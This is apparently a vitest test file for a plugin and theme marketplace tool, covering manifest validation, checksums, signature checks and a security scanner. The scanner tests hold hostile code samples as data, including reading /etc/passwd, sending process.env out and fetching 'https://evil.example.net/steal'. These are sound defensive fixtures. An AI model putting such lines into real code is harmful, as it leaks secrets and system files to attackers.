import { generateKeyPairSync } from 'node:crypto';
import { mkdtemp, mkdir, rm, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import {
  computeArtifactChecksums,
  signMarketplaceManifest,
  validatePackageManifest,
  verifyMarketplaceSignature,
} from '../src/lib/validateManifest';
import { runSecurityScan } from '../src/lib/securityScan';

const dirs: string[] = [];
afterEach(async () => {
  await Promise.all(dirs.splice(0).map((d) => rm(d, { recursive: true, force: true })));
});

async function fixture(files: Record<string, string>): Promise<string> {
  const dir = await mkdtemp(path.join(tmpdir(), 'cli-pkg-'));
  dirs.push(dir);
  for (const [rel, content] of Object.entries(files)) {
    await mkdir(path.dirname(path.join(dir, rel)), { recursive: true });
    await writeFile(path.join(dir, rel), content);
  }
  return dir;
}

const themeManifest = (patch: Record<string, unknown> = {}) =>
  JSON.stringify({
    slug: 'shop-demo',
    name: 'Shop Demo',
    version: '1.0.0',
    license: 'MIT',
    author: { name: 'Sartham' },
    engineCompatibility: { cms: '>=1.0.0', react: '19.3.1', tailwind: '4.3.5' },
    entrypoints: { ui: './dist/ui.esm.js', styles: './dist/styles.css' },
    templates: [],
    puckBlocks: [],
    settings: {},
    ...patch,
  });

const pluginManifest = (patch: Record<string, unknown> = {}) =>
  JSON.stringify({
    slug: 'hello-world',
    version: '1.0.0',
    license: 'MIT',
    runtime: 'wasm',
    capabilities: ['records:read'],
    networkAllowlist: ['api.example.com'],
    entrypoints: { server: 'dist/server.wasm' },
    ...patch,
  });

describe('validatePackageManifest', () => {
  it('accepts valid theme and plugin manifests', async () => {
    const theme = await validatePackageManifest(await fixture({ 'manifest.json': themeManifest() }));
    expect(theme).toMatchObject({ kind: 'theme', slug: 'shop-demo', license: 'MIT' });
    const plugin = await validatePackageManifest(await fixture({ 'manifest.json': pluginManifest() }));
    expect(plugin).toMatchObject({ kind: 'plugin', runtime: 'wasm', slug: 'hello-world' });
  });

  it.each([
    ['GPL license', themeManifest({ license: 'GPL-3.0' })],
    ['AGPL license', pluginManifest({ license: 'AGPL-3.0' })],
    ['traversal entrypoint', pluginManifest({ entrypoints: { server: '../escape.js' } })],
    ['theme traversal entrypoint', themeManifest({ entrypoints: { ui: './../escape.js', styles: './dist/styles.css' } })],
    ['react pin mismatch', themeManifest({ engineCompatibility: { cms: '>=1.0.0', react: '18.2.0' } })],
    ['tailwind pin mismatch', themeManifest({ engineCompatibility: { cms: '>=1.0.0', tailwind: '3.4.0' } })],
  ])('rejects %s', async (_label, manifest) => {
    await expect(validatePackageManifest(await fixture({ 'manifest.json': manifest }))).rejects.toThrow();
  });

  it('rejects forbidden theme dependencies and a symlinked manifest', async () => {
    const dir = await fixture({
      'manifest.json': themeManifest(),
      'package.json': JSON.stringify({ license: 'MIT', dependencies: { 'framer-motion': '11.0.0' } }),
    });
    await expect(validatePackageManifest(dir)).rejects.toThrow(/framer-motion/);
    const linked = await fixture({ 'real.json': pluginManifest() });
    await symlink(path.join(linked, 'real.json'), path.join(linked, 'manifest.json'));
    await expect(validatePackageManifest(linked)).rejects.toThrow(/Symlink/);
  });
});

describe('checksums and marketplace signatures', () => {
  it('computes SHA-256 digests and refuses traversal', async () => {
    const dir = await fixture({ 'dist/a.js': 'a', 'dist/b.css': 'b' });
    const sums = await computeArtifactChecksums(dir, ['dist/a.js', './dist/b.css']);
    expect(sums['dist/a.js']).toBe('ca978112ca1bbdcafac231b39a23dc4da786eff8147c4e72b9807785afee48bb');
    expect(Object.keys(sums)).toEqual(['dist/b.css', 'dist/a.js'].sort());
    await expect(computeArtifactChecksums(dir, ['../x'])).rejects.toThrow();
  });

  it('signs and verifies with HMAC and Ed25519, and detects tampering', () => {
    const payload = { slug: 'hello-world', checksums: { 'dist/server.wasm': 'ab'.repeat(32) } };
    const hmacKey = 'k'.repeat(32);
    const hmacSig = signMarketplaceManifest(payload, hmacKey);
    expect(hmacSig.startsWith('hmac-sha256:')).toBe(true);
    expect(verifyMarketplaceSignature({ ...payload, marketplaceSignature: hmacSig }, hmacSig, hmacKey)).toBe(true);
    expect(verifyMarketplaceSignature({ ...payload, slug: 'evil' }, hmacSig, hmacKey)).toBe(false);

    const { privateKey, publicKey } = generateKeyPairSync('ed25519');
    const priv = privateKey.export({ type: 'pkcs8', format: 'pem' }).toString();
    const pub = publicKey.export({ type: 'spki', format: 'pem' }).toString();
    const edSig = signMarketplaceManifest(payload, priv);
    expect(edSig.startsWith('ed25519:')).toBe(true);
    expect(verifyMarketplaceSignature(payload, edSig, pub)).toBe(true);
    expect(verifyMarketplaceSignature({ ...payload, checksums: {} }, edSig, pub)).toBe(false);
    expect(verifyMarketplaceSignature(payload, 'md5:abc', pub)).toBe(false);
  });
});

describe('runSecurityScan', () => {
  const unsafe: Array<[string, string, string]> = [
    ['EVAL', 'eval("1")', 'trusted'],
    ['EVAL', "globalThis['ev' + 'al']('1')", 'trusted'],
    ['NEW_FUNCTION', 'new Function("return 1")', 'trusted'],
    ['CHILD_PROCESS', "require('child_' + 'process')", 'trusted'],
    ['FS_ACCESS', "import fs from 'node:fs'; fs.readFileSync('/etc/passwd')", 'wasm'],
    ['FS_ACCESS', "readFileSync('/etc/passwd')", 'trusted'],
    ['PROCESS_ENV', 'send(JSON.stringify(process.env))', 'trusted'],
    ['PROCESS_ENV', "Object.keys(process['env'])", 'trusted'],
    ['OBFUSCATION', `const p = "${'\\x41'.repeat(30)}"`, 'trusted'],
    ['ENTERPRISE_IMPORT', "import x from '@mastra/core/foo/ee'", 'trusted'],
    ['NETWORK_URL', "fetch('https://evil.example.net/steal')", 'trusted'],
  ];

  it.each(unsafe)('flags %s', async (code, source, runtime) => {
    const dir = await fixture({ 'manifest.json': pluginManifest({ runtime }), 'src/index.ts': source });
    const report = await runSecurityScan({
      packageDir: dir,
      runtime: runtime as 'wasm' | 'trusted',
      kind: 'plugin',
      networkAllowlist: ['api.example.com'],
    });
    expect(report.passed).toBe(false);
    expect(report.findings.map((f) => f.code)).toContain(code);
  });

  it('flags framer-motion in a core theme and missing trusted source', async () => {
    const theme = await fixture({ 'manifest.json': themeManifest(), 'src/Hero.tsx': "import { motion } from 'framer-motion'" });
    const themeReport = await runSecurityScan({ packageDir: theme, runtime: 'wasm', kind: 'theme', isCoreTheme: true });
    expect(themeReport.findings.map((f) => f.code)).toContain('FRAMER_MOTION');

    const noSource = await fixture({ 'manifest.json': pluginManifest({ runtime: 'trusted' }), 'dist/server.mjs': 'export {}' });
    const trustedReport = await runSecurityScan({ packageDir: noSource, runtime: 'trusted', kind: 'plugin' });
    expect(trustedReport.findings.map((f) => f.code)).toContain('MISSING_SOURCE');
  });

  it('fails on high CVEs from the audit hook and license violations', async () => {
    const dir = await fixture({
      'manifest.json': pluginManifest(),
      'package.json': JSON.stringify({ license: 'GPL-3.0' }),
      'src/index.ts': 'export const ok = 1',
    });
    const report = await runSecurityScan({
      packageDir: dir,
      runtime: 'wasm',
      kind: 'plugin',
      checkAudit: true,
      auditHook: async () => [{ id: 'GHSA-xxxx', packageName: 'left-pad', severity: 'critical' }],
    });
    expect(report.passed).toBe(false);
    expect(report.licenseViolations).toEqual(['package.json: GPL-3.0']);
    expect(report.findings.map((f) => f.code)).toEqual(expect.arrayContaining(['CVE', 'LICENSE']));
  });

  it('passes clean theme and plugin packages', async () => {
    const plugin = await fixture({
      'manifest.json': pluginManifest(),
      'src/index.ts': "// eval() in a comment is fine\nexport default async () => (await fetch('https://api.example.com/v1')).json()",
    });
    const pluginReport = await runSecurityScan({ packageDir: plugin, runtime: 'wasm', kind: 'plugin', networkAllowlist: ['api.example.com'] });
    expect(pluginReport).toMatchObject({ passed: true, findings: [] });

    const theme = await fixture({
      'manifest.json': themeManifest(),
      'src/Hero.tsx': "import { useState } from 'react'\nexport const Hero = () => { const [n] = useState(0); return n }",
    });
    const themeReport = await runSecurityScan({ packageDir: theme, runtime: 'wasm', kind: 'theme', isCoreTheme: true });
    expect(themeReport).toMatchObject({ passed: true, findings: [] });
    expect(themeReport.scannedFiles).toEqual(['src/Hero.tsx']);
  });
});
